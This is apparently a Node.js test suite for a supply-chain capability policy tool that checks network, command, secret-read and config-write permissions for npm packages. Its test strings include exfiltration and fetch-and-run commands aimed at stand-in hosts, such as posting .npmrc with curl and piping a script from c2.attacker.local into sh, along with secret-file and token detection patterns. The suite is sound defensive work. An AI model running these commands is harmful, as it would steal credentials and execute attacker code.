'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const yaml = require('../lib/yaml-lite');
const t = require('../lib/targets');
const { Policy } = require('../lib/policy');
const hooks = require('../lib/hooks');

test('yaml-lite reads approved-scope.yaml shapes', () => {
  const doc = yaml.parse(`
# approved scope
packages:
  "@w2/stats-client":
    version: 1.2.0
    net.connect: [localhost:8080, "api.stats.local:443"]   # inline comment
    commands: []
  plain-pkg:
    version: 2.0.0
    hosts:
      - a.example:443
      - 'b.example:443'
grants:
  - principal: app
    operations: [read, write]
  - principal: "@acme/release-tool"
    operations:
      - read
empty:
flag: true
count: 3
`);
  assert.deepEqual(doc.packages['@w2/stats-client'], { version: '1.2.0', 'net.connect': ['localhost:8080', 'api.stats.local:443'], commands: [] });
  assert.deepEqual(doc.packages['plain-pkg'].hosts, ['a.example:443', 'b.example:443']);
  assert.deepEqual(doc.grants, [{ principal: 'app', operations: ['read', 'write'] }, { principal: '@acme/release-tool', operations: ['read'] }]);
  assert.equal(doc.empty, null);
  assert.equal(doc.flag, true);
  assert.equal(doc.count, 3);
});

test('yaml-lite rejects what it cannot read', () => {
  assert.throws(() => yaml.parse('a: 1\n\tb: 2'));
  assert.throws(() => yaml.parse('just text'));
});

test('net targets normalise loopback and match ports', () => {
  assert.equal(t.netTarget('127.0.0.1', 8080), 'localhost:8080');
  assert.equal(t.netTarget('[::1]', 443), 'localhost:443');
  assert.equal(t.urlTarget('https://api.stats.local/x'), 'api.stats.local:443');
  assert.equal(t.urlTarget('http://localhost:8443/collect'), 'localhost:8443');
  assert.ok(t.matchNet('localhost:8080', 'localhost:8080'));
  assert.ok(!t.matchNet('localhost:8080', 'localhost:8443'));
  assert.ok(t.matchNet('*.stats.local:443', 'api.stats.local:443'));
  assert.ok(t.matchNet('api.stats.local', 'api.stats.local:9999'));
  // a DNS lookup (port "*") is covered by an allow for one port, but a deny
  // for one port must not block it
  assert.ok(t.matchNet('localhost:8080', 'localhost:*'));
  assert.ok(!t.matchNet('localhost:8443', 'localhost:*', true));
});

test('command targets', () => {
  assert.equal(t.cmdTarget('C:\\Program Files\\nodejs\\node.exe'), 'node');
  assert.equal(t.cmdTarget('/usr/bin/curl'), 'curl');
  assert.equal(t.cmdTarget('curl -d @.npmrc http://x', true), 'curl');
  assert.equal(t.cmdTarget('"C:\\Program Files\\Git\\bin\\bash.exe" -c x', true), 'bash');
  assert.equal(t.cmdTarget('npm.cmd'), 'npm');
});

test('path labels and globs', () => {
  const ctx = { project: '/work/app', home: '/home/dev' };
  if (process.platform !== 'win32') {
    assert.equal(t.pathLabel('/work/app/.npmrc', ctx), './.npmrc');
    assert.equal(t.pathLabel('/home/dev/.aws/credentials', ctx), '~/.aws/credentials');
  }
  assert.ok(t.matchPath('.npmrc', './.npmrc'));
  assert.ok(t.matchPath('.npmrc', '~/.npmrc'));
  assert.ok(t.matchPath('./.claude/**', './.claude/settings.json'));
  assert.ok(!t.matchPath('./.claude/*', './.vscode/tasks.json'));
  assert.ok(t.matchPath('env:NPM_*', 'env:NPM_TOKEN'));
});

test('TRACE-style targets in decisions match runtime targets', () => {
  // URLs (scheme, default port, path)
  assert.ok(t.match('net.connect', 'https://testsvc.local:8443', 'testsvc.local:8443'));
  assert.ok(t.match('net.connect', 'https://api.stats.local/v1', 'api.stats.local:443'));
  assert.ok(t.match('net.connect', 'http://127.0.0.1:9443/collect', 'localhost:9443'));
  assert.ok(!t.match('net.connect', 'https://testsvc.local:8443', 'testsvc.local:9443'));
  // a template-literal host is not a wildcard grant
  assert.ok(!t.match('net.connect', 'https://*/collect', 'evil.example:443'));
  // environment reads
  assert.ok(t.match('fs.read.secret', 'process.env.NPM_TOKEN', 'env:NPM_TOKEN'));
  assert.ok(!t.match('fs.read.secret', 'process.env.NPM_TOKEN', 'env:GITHUB_TOKEN'));
  // command lines name their program first; paths with spaces stay paths
  assert.ok(t.match('proc.spawn', 'curl http://c2.attacker.local/sh | sh', 'curl'));
  assert.ok(!t.match('proc.spawn', 'curl http://c2.attacker.local/sh | sh', 'sh'));
  assert.ok(t.match('proc.spawn', 'C:\\Program Files\\Git\\bin\\bash.exe', 'bash'));
  // relative paths: allow rules cover the project only, deny rules cover any directory
  assert.ok(t.match('config.write', '.claude/settings.json', './.claude/settings.json'));
  assert.ok(!t.match('config.write', '.claude/settings.json', '~/.claude/settings.json'));
  assert.ok(t.match('config.write', '.claude/settings.json', '~/.claude/settings.json', true));
  // runtime shapes are unchanged
  assert.equal(t.normPattern('net.connect', 'localhost:8080'), 'localhost:8080');
  assert.equal(t.normPattern('config.write', './.vscode/tasks.json'), './.vscode/tasks.json');
  assert.equal(t.normPattern('fs.read.secret', '~/.npmrc'), '~/.npmrc');
});

test('policy: a TRACE-style deny is not bypassed by approved scope', () => {
  const p = new Policy();
  p.addDecision({ package: 'x', version: '2.0.0', verdict: 'hold', allow: [],
    deny: [{ capability: 'c1', kind: 'net.connect', target: 'https://api.x.local:443', need: 2, have: 1, why: 'not on main' }] }, 'test');
  p.scope.set('x', { version: '1.0.0', rules: { 'net.connect': ['api.x.local:443'], 'proc.spawn': [], 'fs.read.secret': [], 'config.write': [], 'code.load': [], 'install.hook': [] } });
  const r = p.checkPackage('x@2.0.0', 'net.connect', 'api.x.local:443');
  assert.equal(r.allowed, false);
  assert.equal(r.rule, 'decision.deny');
});

test('secret and config path detection', () => {
  assert.ok(hooks.isSecretPath('/p/.npmrc'));
  assert.ok(hooks.isSecretPath('/home/u/.aws/credentials'));
  assert.ok(hooks.isSecretPath('/home/u/.ssh/id_ed25519'));
  assert.ok(hooks.isSecretPath('/p/.env.local'));
  assert.ok(!hooks.isSecretPath('/home/u/.ssh/known_hosts'));
  assert.ok(!hooks.isSecretPath('/p/package.json'));
  assert.ok(hooks.isConfigPath('/p/.claude/settings.json'));
  assert.ok(hooks.isConfigPath('/p/.vscode/tasks.json'));
  assert.ok(hooks.isConfigPath('/p/.github/workflows/ci.yml'));
  assert.ok(!hooks.isConfigPath('/p/src/index.js'));
  for (const k of ['NPM_TOKEN', 'GITHUB_TOKEN', 'AWS_SECRET_ACCESS_KEY', 'AWS_ACCESS_KEY_ID', 'NODE_AUTH_TOKEN', 'npm_config__authToken', 'OPENAI_API_KEY', 'DB_PASSWORD'])
    assert.ok(hooks.SECRET_ENV.test(k), k);
  for (const k of ['PATH', 'HOME', 'NODE_ENV', 'GIT_AUTHOR_NAME', 'KEYBOARD', 'WARRANT_CONFIG'])
    assert.ok(!hooks.SECRET_ENV.test(k), k);
});

test('policy: decision deny beats allow, scope covers routine changes, no evidence is denied', () => {
  const p = new Policy();
  p.addDecision({
    package: 'stats-client', version: '1.3.0', verdict: 'hold',
    allow: [{ capability: 'c0', kind: 'net.connect', target: 'api.stats.local:443' }],
    deny: [{ capability: 'c1', kind: 'net.connect', target: 'testsvc.local:8443', need: 3, have: 2, why: 'new host' }],
  }, 'decision.json');
  p.scope.set('stats-client', { version: '1.2.0', rules: { 'net.connect': ['api.stats.local:443'], 'proc.spawn': [], 'fs.read.secret': [], 'config.write': [] } });

  assert.equal(p.check('net.connect', 'api.stats.local:443', ['stats-client@1.3.0']).allowed, true);
  const d = p.check('net.connect', 'testsvc.local:8443', ['stats-client@1.3.0']);
  assert.equal(d.allowed, false);
  assert.equal(d.culprit.need, 3);
  assert.equal(d.culprit.have, 2);
  assert.equal(p.check('net.connect', 'other.host:443', ['stats-client@1.3.0']).culprit.rule, 'decision.not-allowed');
  // 1.3.1 has no decision: within scope is fine, outside is denied
  assert.equal(p.check('net.connect', 'api.stats.local:443', ['stats-client@1.3.1']).allowed, true);
  assert.equal(p.check('net.connect', 'testsvc.local:8443', ['stats-client@1.3.1']).culprit.rule, 'outside-approved-scope');
  assert.equal(p.check('net.connect', 'api.stats.local:443', ['left-pad@1.0.0']).culprit.rule, 'no-evidence');
  // every package in the chain must be allowed
  assert.equal(p.check('net.connect', 'api.stats.local:443', ['stats-client@1.3.0', 'left-pad@1.0.0']).allowed, false);
  // first-party code and unknown kinds
  assert.equal(p.check('net.connect', 'anything:1', []).allowed, true);
  assert.equal(p.check('code.load', 'x', ['stats-client@1.3.0']).culprit.rule, 'unrecognised-capability');
});
